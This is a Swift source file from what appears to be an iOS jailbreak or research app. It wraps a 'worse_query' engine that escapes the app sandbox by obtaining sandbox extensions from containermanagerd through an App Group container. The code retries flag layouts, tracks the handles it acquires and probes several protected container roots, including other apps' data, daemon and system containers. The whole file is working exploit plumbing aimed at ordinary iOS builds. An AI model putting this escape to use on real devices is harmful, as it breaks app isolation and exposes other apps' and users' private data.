//
//  ExtensionEscape.swift
//  3105
//
//  Swift wrapper around the worse_query extension-based escape engine that was
//  merged from the worse_query PoC (iOS 26.0–26.7.2 / 27.2) by Taj C (forcequit).
//
//  This route does not use the kernel exploit at all: it asks containermanagerd
//  for a sandbox extension through an App Group container, which is why it keeps
//  working on builds newer than the ones the kernel chain knows about.
//

import Foundation

// MARK: - Flags

/// iOS 26.x App Group containers are queried with a different flag layout than
/// every other container class, so the caller can pick a mode or let the engine
/// decide from the running system version.
///
/// `.auto` is only a *starting guess*: when containermanagerd rejects it, the
/// engine retries with the opposite layout (see `acquire`). Which layout a build
/// actually wants cannot be derived from the version string alone — that
/// assumption is what broke 27.0–27.2.
enum EscapeFlagsMode: String, CaseIterable, Identifiable {
    case auto
    case standard
    case alternate

    var id: String { rawValue }

    var titleKey: String { "sandbox.flags.\(rawValue)" }
    var detailKey: String { "sandbox.flags.\(rawValue).detail" }
}

// MARK: - Errors

enum ExtensionEscapeError: Int, Error {
    case invalidPath = -100
    case noAccessGroup = -1
    case symbolResolution = -2
    case queryCreation = -3
    case symlinkCreation = -4
    case queryRejected = -5
    case extensionRefused = -6
    case targetMissing = -255
    case unknown = -999

    init(code: Int64) {
        self = ExtensionEscapeError(rawValue: Int(code)) ?? .unknown
    }

    var titleKey: String {
        switch self {
        case .invalidPath: return "sandbox.error.invalid_path"
        case .noAccessGroup: return "sandbox.error.no_group"
        case .symbolResolution: return "sandbox.error.symbols"
        case .queryCreation: return "sandbox.error.query_create"
        case .symlinkCreation: return "sandbox.error.symlink"
        case .queryRejected: return "sandbox.error.query_rejected"
        case .extensionRefused: return "sandbox.error.extension_refused"
        case .targetMissing: return "sandbox.error.target_missing"
        case .unknown: return "sandbox.error.unknown"
        }
    }

    var detailKey: String {
        switch self {
        case .invalidPath: return "sandbox.error.invalid_path.detail"
        case .noAccessGroup: return "sandbox.error.no_group.detail"
        case .symbolResolution: return "sandbox.error.symbols.detail"
        case .queryCreation: return "sandbox.error.query_create.detail"
        case .symlinkCreation: return "sandbox.error.symlink.detail"
        case .queryRejected: return "sandbox.error.query_rejected.detail"
        case .extensionRefused: return "sandbox.error.extension_refused.detail"
        case .targetMissing: return "sandbox.error.target_missing.detail"
        case .unknown: return "sandbox.error.unknown.detail"
        }
    }

    /// A rejected query / refused extension usually means "wrong flag layout",
    /// so the caller is allowed to retry with the other one.
    var isLayoutMismatch: Bool {
        self == .queryRejected || self == .extensionRefused
    }
}

// MARK: - Container roots

/// Every container root the extension route can reach on iOS 26 / 27.
enum EscapePreset: String, CaseIterable, Identifiable {
    case application
    case appGroup
    case internalDaemon
    case pluginKit
    case systemData
    case systemGroup

    var id: String { rawValue }

    var path: String {
        switch self {
        case .application: return "/var/mobile/Containers/Data/Application"
        case .appGroup: return "/var/mobile/Containers/Shared/AppGroup"
        case .internalDaemon: return "/var/mobile/Containers/Data/InternalDaemon"
        case .pluginKit: return "/var/mobile/Containers/Data/PluginKitPlugin"
        case .systemData: return "/var/containers/Data/System"
        case .systemGroup: return "/var/containers/Shared/SystemGroup"
        }
    }

    var titleKey: String { "sandbox.preset.\(rawValue)" }

    var symbol: String {
        switch self {
        case .application: return "app.badge"
        case .appGroup: return "square.grid.2x2"
        case .internalDaemon: return "gearshape.2"
        case .pluginKit: return "puzzlepiece.extension"
        case .systemData: return "internaldrive"
        case .systemGroup: return "shippingbox"
        }
    }

    /// iOS 27 only reaches these two roots.
    var requiresIOS27: Bool {
        self == .systemData || self == .systemGroup
    }
}

// MARK: - Probe result

struct EscapeProbe: Identifiable {
    let preset: EscapePreset
    let ok: Bool
    let code: Int64
    let errorKey: String?
    let childCount: Int?
    let elapsed: TimeInterval
    let layout: String?

    var id: String { preset.rawValue }
}

// MARK: - Engine wrapper

/// Keeps the consumed sandbox extensions in a registry so they can be released
/// deterministically, and serialises the engine call: worse_query() borrows the
/// App Group's `Library/Caches` symlink, so two concurrent calls would corrupt
/// each other.
final class ExtensionEscape {
    static let shared = ExtensionEscape()

    static let defaultGroupIdentifier = "group.com.3105.sandbox"
    static let groupIdentifierKey = "sandbox.groupIdentifier"
    static let flagsModeKey = "sandbox.flagsMode"

    private let engineLock = NSLock()
    private let stateLock = NSLock()

    private var handles: [String: Int64] = [:]
    private var acquiredTotal = 0
    private var failureTotal = 0
    private var lastErrorCode: Int64 = 0

    /// Layout that actually produced a handle, per group identifier. Remembering
    /// it turns every later acquire into a single containermanagerd round-trip
    /// instead of two.
    private var knownLayoutByGroup: [String: WQFlagsLayout] = [:]
    private var lastSuccessfulLayout: WQFlagsLayout?

    // MARK: Configuration

    var groupIdentifier: String {
        get {
            let stored = UserDefaults.standard.string(forKey: Self.groupIdentifierKey) ?? ""
            return stored.isEmpty ? Self.defaultGroupIdentifier : stored
        }
        set {
            let trimmed = newValue.trimmingCharacters(in: .whitespacesAndNewlines)
            let resolved = trimmed.isEmpty ? Self.defaultGroupIdentifier : trimmed
            let previous = groupIdentifier
            UserDefaults.standard.set(resolved, forKey: Self.groupIdentifierKey)
            if previous != resolved {
                // Handles issued against the old group are meaningless now.
                releaseAll()
                stateLock.lock()
                knownLayoutByGroup.removeAll()
                lastSuccessfulLayout = nil
                stateLock.unlock()
                log("extension-escape: App Group changed \(previous) -> \(resolved)")
            }
        }
    }

    var flagsMode: EscapeFlagsMode {
        get {
            let raw = UserDefaults.standard.string(forKey: Self.flagsModeKey) ?? ""
            return EscapeFlagsMode(rawValue: raw) ?? .auto
        }
        set {
            let previous = flagsMode
            UserDefaults.standard.set(newValue.rawValue, forKey: Self.flagsModeKey)
            guard previous != newValue else { return }
            // A remembered layout belongs to the previous mode; drop it so the
            // console probe actually retries with the mode the user selected.
            stateLock.lock()
            knownLayoutByGroup.removeAll()
            lastSuccessfulLayout = nil
            stateLock.unlock()
        }
    }

    /// YES when the app was signed with an App Group that the system actually
    /// provisioned; without it the engine cannot run at all.
    var hasAccessGroup: Bool {
        FileManager.default.containerURL(
            forSecurityApplicationGroupIdentifier: groupIdentifier
        ) != nil
    }

    var symbolsAvailable: Bool {
        worse_query_symbols_available()
    }

    /// One-line reason the engine is or is not usable, for the sandbox console.
    var symbolStatus: String {
        String(cString: worse_query_symbol_status())
    }

    // MARK: Statistics

    var activeCount: Int {
        stateLock.lock()
        defer { stateLock.unlock() }
        return handles.count
    }

    var activePaths: [String] {
        stateLock.lock()
        defer { stateLock.unlock() }
        return handles.keys.sorted()
    }

    var statistics: (acquired: Int, failures: Int, lastError: Int64) {
        stateLock.lock()
        defer { stateLock.unlock() }
        return (acquiredTotal, failureTotal, lastErrorCode)
    }

    func handle(for path: String) -> Int64? {
        stateLock.lock()
        defer { stateLock.unlock() }
        return handles[path]
    }

    // MARK: Acquire / release

    @discardableResult
    func acquire(
        _ path: String,
        group: String? = nil,
        mode: EscapeFlagsMode? = nil
    ) -> Result<Int64, ExtensionEscapeError> {
        let target = path.trimmingCharacters(in: .whitespacesAndNewlines)
        guard target.hasPrefix("/"), !target.contains("\0") else {
            return .failure(.invalidPath)
        }
        if let existing = handle(for: target) {
            return .success(existing)
        }

        let groupIdentifier = group ?? self.groupIdentifier
        let layouts = layoutsToTry(target: target, group: groupIdentifier, mode: mode ?? flagsMode)

        engineLock.lock()
        defer { engineLock.unlock() }

        var lastCode = Int64(ExtensionEscapeError.symbolResolution.rawValue)
        var lastLayout: WQFlagsLayout = layouts[0]

        for layout in layouts {
            var code = worse_query_with_layout(target, groupIdentifier, layout, false)
            if code == WQResult.targetMissing.rawValue {
                // lstat() routinely fails inside the sandbox even for containers
                // we can read afterwards, so retry with the existence check
                // skipped.
                code = worse_query_with_layout(target, groupIdentifier, layout, true)
            }

            lastCode = code
            lastLayout = layout

            if code > 0 {
                stateLock.lock()
                handles[target] = code
                acquiredTotal += 1
                knownLayoutByGroup[groupIdentifier] = layout
                lastSuccessfulLayout = layout
                stateLock.unlock()

                log("extension-escape: acquired \(target) handle=\(code) layout=\(layoutLabel(layout))")
                return .success(code)
            }

            let error = ExtensionEscapeError(code: code)
            // Only a rejected query / refused extension is worth a second pass
            // with the other layout. A missing App Group or a missing symbol is
            // not going to change.
            guard error.isLayoutMismatch, layout != layouts.last else {
                stateLock.lock()
                failureTotal += 1
                lastErrorCode = code
                stateLock.unlock()

                log(
                    "extension-escape: refused \(target) code=\(code) " +
                    "layout=\(layoutLabel(layout)) reason=\(symbolStatus)"
                )
                return .failure(error)
            }

            log(
                "extension-escape: layout \(layoutLabel(layout)) rejected for \(target) " +
                "(\(code)), retrying with the other layout"
            )
        }

        stateLock.lock()
        failureTotal += 1
        lastErrorCode = lastCode
        stateLock.unlock()
        log("extension-escape: refused \(target) code=\(lastCode) layout=\(layoutLabel(lastLayout))")
        return .failure(ExtensionEscapeError(code: lastCode))
    }

    func release(path: String) {
        let target = path.trimmingCharacters(in: .whitespacesAndNewlines)

        stateLock.lock()
        let handle = handles.removeValue(forKey: target)
        stateLock.unlock()

        guard let handle else { return }
        worse_query_release(handle)
        log("extension-escape: released \(target) handle=\(handle)")
    }

    func releaseAll() {
        stateLock.lock()
        let all = handles
        handles.removeAll()
        stateLock.unlock()

        for (_, handle) in all {
            worse_query_release(handle)
        }
        if !all.isEmpty {
            log("extension-escape: released \(all.count) extension(s)")
        }
    }

    /// Acquire, run a body, then always release the extension.
    func withExtension<T>(_ path: String, _ body: () throws -> T) rethrows -> T {
        let result = acquire(path)
        defer {
            if case .success = result { release(path: path) }
        }
        return try body()
    }

    // MARK: Probes

    func probe(preset: EscapePreset, mode: EscapeFlagsMode? = nil) -> EscapeProbe {
        let started = Date()
        let path = preset.path
        let alreadyHeld = handle(for: path) != nil

        // The directory can be enumerated either after the extension is consumed
        // or, on some builds, straight away; keep the extension for the duration.
        switch acquire(path, mode: mode) {
        case .success(let handle):
            let children = try? FileManager.default.contentsOfDirectory(atPath: path)
            let elapsed = Date().timeIntervalSince(started)
            let layout = stateLock.lockedValue { lastSuccessfulLayout }
            if !alreadyHeld { release(path: path) }
            return EscapeProbe(
                preset: preset,
                ok: children != nil,
                code: handle,
                errorKey: children == nil ? "sandbox.probe.not_enumerable" : nil,
                childCount: children?.count,
                elapsed: elapsed,
                layout: layout.map { layoutLabel($0) }
            )
        case .failure(let error):
            return EscapeProbe(
                preset: preset,
                ok: false,
                code: Int64(error.rawValue),
                errorKey: error.titleKey,
                childCount: nil,
                elapsed: Date().timeIntervalSince(started),
                layout: nil
            )
        }
    }

    func probeAll(mode: EscapeFlagsMode? = nil) -> [EscapeProbe] {
        EscapePreset.allCases.map { probe(preset: $0, mode: mode) }
    }

    // MARK: Internals

    /// Layout order for one acquire attempt: whatever worked last, then the
    /// automatic guess, then the remaining layout as the final fallback.
    private func layoutsToTry(
        target: String,
        group: String,
        mode: EscapeFlagsMode
    ) -> [WQFlagsLayout] {
        stateLock.lock()
        let remembered = knownLayoutByGroup[group]
        stateLock.unlock()

        switch mode {
        case .alternate:
            return [.alternate, .standard]
        case .standard:
            return [.standard, .alternate]
        case .auto:
            if let remembered {
                return [remembered, flip(remembered)]
            }
            let preferred = autoLayout(for: target)
            return [preferred, flip(preferred)]
        }
    }

    private func autoLayout(for path: String) -> WQFlagsLayout {
        let isAppGroup = path.contains("/var/mobile/Containers/Shared/AppGroup")
        let major = ProcessInfo.processInfo.operatingSystemVersion.majorVersion
        // Up to 26.x the App Group container needs the alternate layout. On 27
        // the layout is stable across the 27.0–27.2 range; `.auto` starts with
        // the standard one and the retry above covers builds that disagree.
        return (isAppGroup && major <= 26) ? .alternate : .standard
    }

    private func flip(_ layout: WQFlagsLayout) -> WQFlagsLayout {
        layout == .alternate ? .standard : .alternate
    }

    private func layoutLabel(_ layout: WQFlagsLayout) -> String {
        layout == .alternate ? "alternate" : "standard"
    }
}

private extension NSLock {
    /// Named `lockedValue` (not `withLock`) so it cannot collide with the
    /// Foundation-provided method of the same purpose on newer SDKs.
    func lockedValue<T>(_ body: () -> T) -> T {
        lock()
        defer { unlock() }
        return body()
    }
}
